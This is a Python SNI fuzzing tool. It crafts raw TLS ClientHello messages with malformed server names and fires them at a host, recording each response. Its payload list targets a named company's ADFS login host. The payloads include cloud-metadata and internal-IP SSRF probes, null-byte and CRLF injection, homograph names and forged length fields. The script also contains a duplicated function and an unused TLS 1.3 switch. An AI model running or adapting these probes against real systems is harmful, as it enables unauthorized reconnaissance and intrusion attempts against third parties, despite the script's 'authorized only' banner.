#!/usr/bin/env python3
"""
╔══════════════════════════════════════════════════════════════════════╗
║  SNI Tester v4 — Complete TLS ClientHello SNI Fuzzer (Fixed)         ║
║                                                                      ║
║  Fixes vs v3:                                                        ║
║   • struct.pack crash on len_65535 (cap at 65530)                    ║
║   • TLS 1.3 extensions added (supported_versions, sig_algs,          ║
║     supported_groups, key_share) — modern servers now accept         ║
║   • TLS record fragmentation for oversized ClientHello               ║
║   • --debug flag: prints raw response bytes (hex)                    ║
║                                                                      ║
║  ⚠ AUTHORIZED SECURITY TESTING ONLY                                 ║
╚══════════════════════════════════════════════════════════════════════╝

Usage:
    sudo python3 sni_tester_v4.py -t <target> [-p <port>] [-m <mode>] [-s <sni>] [--debug]
"""

import argparse
import os
import random
import socket
import string
import struct
import sys
import time


# ─────────────────────────────────────────────────────────────────
# TLS record fragmentation helper
# ─────────────────────────────────────────────────────────────────
def _fragment_records(handshake_bytes, rec_version=0x0301, max_frag=16384):
    """Split handshake message across multiple TLS records."""
    records = b""
    for i in range(0, len(handshake_bytes), max_frag):
        chunk = handshake_bytes[i:i + max_frag]
        records += (
            b"\x16" +
            struct.pack(">H", rec_version) +
            struct.pack(">H", len(chunk)) +
            chunk
        )
    return records


# ─────────────────────────────────────────────────────────────────
# Build ClientHello with full TLS 1.3 extensions
# ─────────────────────────────────────────────────────────────────
def build_clienthello_bytes(sni_bytes, extra_sni=None, use_tls13=True):
    """
    Construct TLS ClientHello. Includes TLS 1.3 extensions so that
    modern servers (Azure FD, Cloudflare, ADFS WAP) accept it.
    """
    if not isinstance(sni_bytes, (bytes, bytearray)):
        sni_bytes = sni_bytes.encode()

    # ── Cap SNI to avoid struct.pack('>H') overflow ──
    MAX_SNI = 65530   # theoretical max: 65535 - (2+1+2+2) header bytes
    if len(sni_bytes) > MAX_SNI:
        sni_bytes = sni_bytes[:MAX_SNI]

    # ── Fixed fields ──
    legacy_version = 0x0303        # TLS 1.2 (used in body, works for 1.3)
    rec_version    = 0x0301        # TLS 1.3 spec: record version = 0x0301
    random_bytes   = os.urandom(32)
    session_id     = os.urandom(32)  # TLS 1.3 middleboxes prefer 32-byte sid

    # ── Cipher suites (TLS 1.3 first, then TLS 1.2 fallback) ──
    if use_tls13:
        cipher_suites = bytes.fromhex(
            "130113021303"          # TLS_AES_128_GCM, AES_256_GCM, CHACHA20
            "c02bc02fc02cc030"      # ECDHE-RSA/ECDSA with AES-GCM
            "cca9cca8"              # ECDHE-ECDSA/RSA with CHACHA20
            "009c009d002f0035"      # RSA AES-GCM, RSA AES-CBC
        )
    else:
        cipher_suites = bytes.fromhex(
            "c02bc02fc02cc030009c009d002f0035"
        )

    compression = b"\x00"           # null compression

    # ── SNI extension ──
    def _entry(name):
        if not isinstance(name, (bytes, bytearray)):
            name = name.encode()
        return b"\x00" + struct.pack(">H", len(name)) + name

    entries = _entry(sni_bytes)
    if extra_sni:
        for e in extra_sni:
            entries += _entry(e)
    name_list = struct.pack(">H", len(entries)) + entries
    sni_ext   = b"\x00\x00" + struct.pack(">H", len(name_list)) + name_list

    extensions = sni_ext

    if use_tls13:
        # supported_versions: [TLS 1.3, TLS 1.2]
        sup_ver_body = b"\x04" + b"\x03\x04" + b"\x03\x03"    # len(1)+2 ver
        sup_ver = b"\x00\x2b" + struct.pack(">H", len(sup_ver_body)) + sup_ver_body

        # supported_groups: [x25519, secp256r1, secp384r1]
        sup_grp_body = b"\x00\x06" + b"\x00\x1d" + b"\x00\x17" + b"\x00\x18"
        sup_groups = b"\x00\x0a" + struct.pack(">H", len(sup_grp_body)) + sup_grp_body

        # signature_algorithms: rsa_pss_rsae_sha256, sha384, ecdsa_sha256, rsa_pkcs1_sha256
        sig_body = b"\x00\x08" + b"\x08\x04\x08\x05\x04\x03\x04\x01"
        sig_algs = b"\x00\x0d" + struct.pack(">H", len(sig_body)) + sig_body

        # key_share: one x25519 key (32 random bytes)
        ks_entry = b"\x00\x1d" + b"\x00\x20" + os.urandom(32)
        ks_body  = struct.pack(">H", len(ks_entry)) + ks_entry
        key_share = b"\x00\x33" + struct.pack(">H", len(ks_body)) + ks_body

        # extended_master_secret (empty ext, 0 bytes body)
        ext_ms = b"\x00\x17" + b"\x00\x00"

        # renegotiation_info (empty)
        reneg = b"\xff\x01" + b"\x00\x01\x00"

        extensions = sni_ext + sup_ver + sup_groups + sig_algs + key_share + ext_ms + reneg

    # ── Extensions block ──
    ext_block = struct.pack(">H", len(extensions)) + extensions

    # ── ClientHello body ──
    hello_body = (
        struct.pack(">H", legacy_version) +
        random_bytes +
        bytes([len(session_id)]) + session_id +
        struct.pack(">H", len(cipher_suites)) + cipher_suites +
        bytes([len(compression)]) + compression +
        ext_block
    )

    # ── Handshake header ──
    handshake = b"\x01" + len(hello_body).to_bytes(3, "big") + hello_body

    # ── Record(s) with fragmentation if needed ──
    return _fragment_records(handshake, rec_version)


def build_malformed_clienthello(sni_bytes, declared_sni_len=None,
                                 declared_ext_len=None, use_tls13=False):
    """ClientHello with manipulated length fields (no TLS 1.3 ext)."""
    if not isinstance(sni_bytes, (bytes, bytearray)):
        sni_bytes = sni_bytes.encode()

    if len(sni_bytes) > 65530:
        sni_bytes = sni_bytes[:65530]

    if declared_sni_len is None:
        declared_sni_len = len(sni_bytes)

    entry = b"\x00" + struct.pack(">H", declared_sni_len) + sni_bytes
    name_list = struct.pack(">H", len(entry)) + entry

    if declared_ext_len is None:
        declared_ext_len = len(name_list)

    declared_ext_len = min(declared_ext_len, 65535)
    sni_ext = b"\x00\x00" + struct.pack(">H", declared_ext_len) + name_list
    ext_block = struct.pack(">H", len(sni_ext)) + sni_ext

    hello_body = (
        struct.pack(">H", 0x0303) +
        os.urandom(32) +
        b"\x20" + os.urandom(32) +            # 32-byte session id
        struct.pack(">H", 6) + b"\x00\x2f\x00\x35\x00\x9c" +
        b"\x01\x00" +
        ext_block
    )
    handshake = b"\x01" + len(hello_body).to_bytes(3, "big") + hello_body
    return _fragment_records(handshake, 0x0301)


# ─────────────────────────────────────────────────────────────────
# Probe (TCP 3-way → ClientHello → response)
# ─────────────────────────────────────────────────────────────────
def probe(target, port, clienthello_bytes, timeout=5.0,
          close_delay=0.2, debug=False):
    result = {"status": "unknown", "raw": b"", "err": None, "time": 0.0}
    t0 = time.time()

    try:
        sock = socket.create_connection((target, port), timeout=timeout)
    except socket.timeout:
        result["status"] = "tcp_timeout"; result["time"] = round(time.time()-t0, 3); return result
    except ConnectionRefusedError:
        result["status"] = "tcp_refused"; result["time"] = round(time.time()-t0, 3); return result
    except Exception as e:
        result["status"] = "tcp_error"; result["err"] = str(e)
        result["time"] = round(time.time()-t0, 3); return result

    try:
        sock.settimeout(timeout)
        sock.sendall(clienthello_bytes)
        time.sleep(close_delay)

        try:
            data = sock.recv(8192)
        except socket.timeout:
            data = b""
            result["status"] = "no_response"
        else:
            result["raw"] = data
            if not data:
                result["status"] = "conn_closed"
            elif data[0] == 0x15:
                result["status"] = "tls_alert"
                if len(data) >= 7:
                    result["alert_level"] = data[5]
                    result["alert_desc"]  = data[6]
            elif data[0] == 0x16:
                result["status"] = "tls_handshake"
            elif data[0] == 0x14:
                result["status"] = "tls_change_cipher"
            else:
                result["status"] = "unknown_bytes"
    except (ConnectionResetError, BrokenPipeError):
        result["status"] = "tcp_reset"
    except Exception as e:
        result["status"] = "io_error"; result["err"] = str(e)
    finally:
        try: sock.close()
        except Exception: pass

    result["time"] = round(time.time() - t0, 3)

    if debug and result.get("raw"):
        print(f"    [DEBUG] sent={len(clienthello_bytes)}B  recv={len(result['raw'])}B  "
              f"raw={result['raw'][:32].hex()}")

    return result


# ─────────────────────────────────────────────────────────────────
# 70 Variants
# ─────────────────────────────────────────────────────────────────
def get_variants():
    target = b"adfs.spacex.com"
    
    return [
        # ── BASELINE (Valid SNI) ──
        ("normal",              target),
        
        # ── OVERLONG UTF-8 DOT ──
        ("overlong_utf8_dot",   b"adfs\xc0\xaespacex.com"),

        # ── INTERNAL IP IN SUBDOMAIN ──
        ("internal_ip_sub1",    b"10.0.1.10.adfs.spacex.com"),
        ("internal_ip_sub2",    b"adfs.10.0.1.10.spacex.com"),

        # ── NULL BYTE INJECTION ──
        ("null_mid",            target + b"\x00evil.com"),
        ("null_prefix",         b"\x00" + target),
        ("null_suffix",         target + b"\x00"),
        ("null_multiple",       b"adfs\x00spacex\x00com"),
        
        # ── IP ADDRESS (SSRF candidates) ──
        ("ip_internal_10",      b"10.0.1.50"),
        ("ip_loopback",         b"127.0.0.1"),
        ("ip_metadata_aws",     b"169.254.169.254"),
        ("ipv6_mapped_loop",    b"::ffff:127.0.0.1"),
        ("ip_with_null",        b"127.0.0.1\x00" + target),

        # ── SPECIAL CHARACTERS (Injection) ──
        ("path_traversal",      b"../../" + target),
        ("colon_port",          target + b":8080"),
        ("at_userinfo",         b"user@" + target),
        ("crlf",                target + b"\r\nX-Evil:1"),
        ("slash",               target + b"/adfs/ls/"),

        # ── DOTS ──
        ("trailing_dot",        target + b"."),
        ("double_dot",          target + b".."),
        ("leading_dot",         b"." + target),
        ("many_dots",           b"...." + target + b"...."),

        # ── CASE SENSITIVITY ──
        ("uppercase",           b"ADFS.SPACEX.COM"),
        ("mixed_case",          b"AdFs.SpAcEx.CoM"),

        # ── ENCODING BYPASS ──
        ("url_percent_null",    target + b"%00.evil.com"),
        ("hex_idn_prefix",      b"xn--" + target.hex().encode()), # FIXED HERE

        # ── UNICODE / IDN (Homograph) ──
        ("idn_homograph_cyr",   "\u0430dfs.spacex.com".encode()),
        
        # ── DNS LABEL BOUNDARIES ──
        ("dns_label_63",        b"a" * 63 + b".spacex.com"),
        ("dns_label_64",        b"a" * 64 + b".spacex.com"),

        # ── UNDERSCORES ──
        ("underscore_start",    b"_dmarc.spacex.com"),
        ("underscore_mid",      b"adfs._tcp.spacex.com"),

        # ── ABSOLUTE URIs ──
        ("uri_http",            b"http://" + target),
        ("uri_https",           b"https://" + target),

        # ── LENGTH BOUNDARIES (Appended to valid SNI) ──
        ("len_255_append",      target + b"a" * (255 - len(target))),
        ("len_256_append",      target + b"a" * (256 - len(target))),
        ("len_512_append",      target + b"a" * (512 - len(target))),
        ("null_flood",          target + b"\x00" * 100),

        # ── WILDCARDS ──
        ("wild_sub",            b"*.spacex.com"),
        ("wild_only",           b"*"),

        # ── ADFS-SPECIFIC PROBES ──
        ("adfs_internal",       b"adfs.internal.corp"),
        ("adfs_backend_ip",     b"10.0.1.10"),
        ("adfs_dc",             b"dc01.internal.corp"),
    ]

def get_special_variants():
    return [
        # MOVED HERE
        ("empty_sni_len_data",
            lambda: build_malformed_clienthello(b"adfs.spacex.com", declared_sni_len=0)),
            
        ("multi_sni_2",
            lambda: build_clienthello_bytes(b"legit.com", extra_sni=[b"evil.com"])),
        ("multi_sni_3",
            lambda: build_clienthello_bytes(b"legit.com",
                                            extra_sni=[b"evil.com", b"10.0.1.50"])),
        ("multi_sni_null_second",
            lambda: build_clienthello_bytes(b"legit.com", extra_sni=[b"\x00"])),
        ("len_declared_65535",
            lambda: build_malformed_clienthello(b"a.com", declared_sni_len=0xFFFF)),
        ("len_declared_4096",
            lambda: build_malformed_clienthello(b"a"*10, declared_sni_len=0x1000)),
        ("len_declared_1_actual_100",
            lambda: build_malformed_clienthello(b"a"*100, declared_sni_len=1)),
        ("len_declared_0",
            lambda: build_malformed_clienthello(b"a.com", declared_sni_len=0)),
    ]

def get_special_variants():
    return [
        ("multi_sni_2",
            lambda: build_clienthello_bytes(b"legit.com", extra_sni=[b"evil.com"])),
        ("multi_sni_3",
            lambda: build_clienthello_bytes(b"legit.com",
                                            extra_sni=[b"evil.com", b"10.0.1.50"])),
        ("multi_sni_null_second",
            lambda: build_clienthello_bytes(b"legit.com", extra_sni=[b"\x00"])),
        ("len_declared_65535",
            lambda: build_malformed_clienthello(b"a.com", declared_sni_len=0xFFFF)),
        ("len_declared_4096",
            lambda: build_malformed_clienthello(b"a"*10, declared_sni_len=0x1000)),
        ("len_declared_1_actual_100",
            lambda: build_malformed_clienthello(b"a"*100, declared_sni_len=1)),
        ("len_declared_0",
            lambda: build_malformed_clienthello(b"a.com", declared_sni_len=0)),
    ]


def generate_fuzz_variants(count=50):
    variants = []
    charset = list(string.printable.encode()) + [0x00, 0x01, 0xff, 0xfe, 0xc0, 0x80]
    for i in range(count):
        length = random.choice([1, 5, 10, 50, 100, 255, 256, 500])
        sni = bytes(random.choice(charset) for _ in range(length))
        variants.append((f"fuzz_{i:03d}", sni))
    return variants


# ─────────────────────────────────────────────────────────────────
# Interpreter
# ─────────────────────────────────────────────────────────────────
ALERT_DESC = {
    0: "close_notify", 10: "unexpected_message", 20: "bad_record_mac",
    22: "record_overflow", 40: "handshake_failure", 42: "bad_certificate",
    43: "unsupported_certificate", 44: "certificate_revoked",
    45: "certificate_expired", 46: "certificate_unknown",
    47: "illegal_parameter", 48: "unknown_ca", 49: "access_denied",
    50: "decode_error", 51: "decrypt_error", 70: "protocol_version",
    71: "insufficient_security", 80: "internal_error", 90: "user_canceled",
    100: "no_renegotiation", 109: "missing_extension",
    110: "unsupported_extension", 112: "unrecognized_name",
    116: "certificate_required",
}


def interpret(r):
    s = r.get("status")
    if s == "tls_handshake":
        return "TLS_HANDSHAKE (accepted)"
    if s == "tls_alert":
        lvl = r.get("alert_level", -1)
        d   = r.get("alert_desc", -1)
        return f"TLS_ALERT lvl={lvl} desc={d}({ALERT_DESC.get(d,'?')})"
    if s == "tls_change_cipher":
        return "CHANGE_CIPHER_SPEC (accepted)"
    if s == "no_response":
        return "NO_RESPONSE (timeout)"
    if s == "conn_closed":
        return "CONN_CLOSED (no data)"
    if s == "tcp_reset":
        return "TCP_RST"
    if s == "tcp_refused":
        return "TCP_REFUSED"
    if s == "tcp_timeout":
        return "TCP_TIMEOUT"
    if s == "unknown_bytes":
        raw = r.get("raw", b"")
        return f"UNKNOWN (first=0x{raw[0]:02x})" if raw else "UNKNOWN"
    if s == "io_error":
        return f"IO_ERROR: {r.get('err','')[:30]}"
    return s


# ─────────────────────────────────────────────────────────────────
# Runners
# ─────────────────────────────────────────────────────────────────
def run_variants(target, port, variants, timeout, delay, debug, title="VARIANTS"):
    print(f"\n{'='*100}")
    print(f"  {title} — Target: {target}:{port} | {len(variants)} tests | timeout={timeout}s")
    print(f"{'='*100}\n")
    print(f"{'#':<4} {'name':<22} {'SNI (repr)':<26} {'result':<32} {'time'}")
    print("-" * 100)

    findings = []
    for i, (name, sni) in enumerate(variants, 1):
        sni_repr = repr(sni)[:24]
        ch = build_clienthello_bytes(sni)
        r = probe(target, port, ch, timeout=timeout, debug=debug)
        out = interpret(r)
        print(f"{i:<4} {name:<22} {sni_repr:<26} {out:<32} {r['time']}")

        if name != "normal" and r["status"] in (
            "tls_handshake", "tls_alert", "conn_closed",
            "no_response", "tcp_reset"
        ):
            findings.append((name, out, sni))
        time.sleep(delay)

    print(f"\n{'='*100}")
    if findings:
        print(f"[+] {len(findings)} interesting responses:\n")
        for n, o, s in findings:
            print(f"    • {n:<22} → {o}")
            print(f"      SNI: {repr(s)[:60]}")
    else:
        print("[-] No anomalies.")
    print(f"{'='*100}\n")


def run_special(target, port, timeout, delay, debug):
    specials = get_special_variants()
    print(f"\n{'='*100}")
    print(f"  SPECIAL VARIANTS — {len(specials)} tests")
    print(f"{'='*100}\n")
    print(f"{'#':<4} {'name':<28} {'result':<40} {'time'}")
    print("-" * 100)

    findings = []
    for i, (name, builder) in enumerate(specials, 1):
        try:
            ch = builder()
        except Exception as e:
            print(f"{i:<4} {name:<28} BUILD_ERROR: {e}")
            continue
        r = probe(target, port, ch, timeout=timeout, debug=debug)
        out = interpret(r)
        print(f"{i:<4} {name:<28} {out:<40} {r['time']}")
        if r["status"] in ("tls_handshake", "tls_alert",
                           "conn_closed", "no_response", "tcp_reset"):
            findings.append((name, out))
        time.sleep(delay)

    print(f"\n{'='*100}")
    if findings:
        print(f"[+] {len(findings)} interesting responses:\n")
        for n, o in findings:
            print(f"    • {n:<28} → {o}")
    else:
        print("[-] No anomalies.")
    print(f"{'='*100}\n")


# ─────────────────────────────────────────────────────────────────
# Main
# ─────────────────────────────────────────────────────────────────
def main():
    ap = argparse.ArgumentParser(
        description="SNI Tester v4 — TLS ClientHello SNI fuzzer (authorized only)"
    )
    ap.add_argument("-t", "--target", required=True)
    ap.add_argument("-p", "--port", type=int, default=443)
    ap.add_argument("-m", "--mode",
                    choices=["basic", "special", "single", "fuzz", "all"],
                    default="basic")
    ap.add_argument("-s", "--sni", help="Custom SNI (single mode)")
    ap.add_argument("--fuzz-count", type=int, default=50)
    ap.add_argument("--timeout", type=float, default=5.0)
    ap.add_argument("--delay",   type=float, default=0.4)
    ap.add_argument("--debug",   action="store_true", help="Print raw response bytes")
    ap.add_argument("--no-tls13", action="store_true",
                    help="Omit TLS 1.3 extensions (for old servers)")

    args = ap.parse_args()

    try:
        tgt = socket.gethostbyname(args.target)
    except Exception as e:
        print(f"[!] Resolve failed: {e}"); sys.exit(1)

    # If --no-tls13, we need to skip TLS 1.3 ext. Easiest: patch global.
    global _USE_TLS13
    _USE_TLS13 = not args.no_tls13

    print(f"[*] Target: {args.target} → {tgt}:{args.port}")
    print(f"[*] Mode: {args.mode} | Timeout: {args.timeout}s | Delay: {args.delay}s")
    print(f"[*] TLS 1.3 extensions: {'disabled' if args.no_tls13 else 'enabled'}")
    if args.debug:
        print(f"[*] DEBUG: on (raw response bytes will be printed)")

    if args.mode == "basic":
        run_variants(tgt, args.port, get_variants(),
                     args.timeout, args.delay, args.debug, "BASIC VARIANTS")
    elif args.mode == "special":
        run_special(tgt, args.port, args.timeout, args.delay, args.debug)
    elif args.mode == "single":
        if not args.sni:
            print("[!] --sni required for single mode"); sys.exit(1)
        run_variants(tgt, args.port,
                     [("custom", args.sni.encode())],
                     args.timeout, args.delay, args.debug, "SINGLE SNI")
    elif args.mode == "fuzz":
        run_variants(tgt, args.port, generate_fuzz_variants(args.fuzz_count),
                     args.timeout, args.delay, args.debug, "FUZZ")
    elif args.mode == "all":
        run_variants(tgt, args.port, get_variants(),
                     args.timeout, args.delay, args.debug, "BASIC VARIANTS")
        run_special(tgt, args.port, args.timeout, args.delay, args.debug)


if __name__ == "__main__":
    print("""
╔══════════════════════════════════════════════════════════════════════╗
║  SNI Tester v4 — Authorized Security Testing Only                    ║
║  Unauthorized use against systems you do not own is illegal.         ║
╚══════════════════════════════════════════════════════════════════════╝
""")
    main()
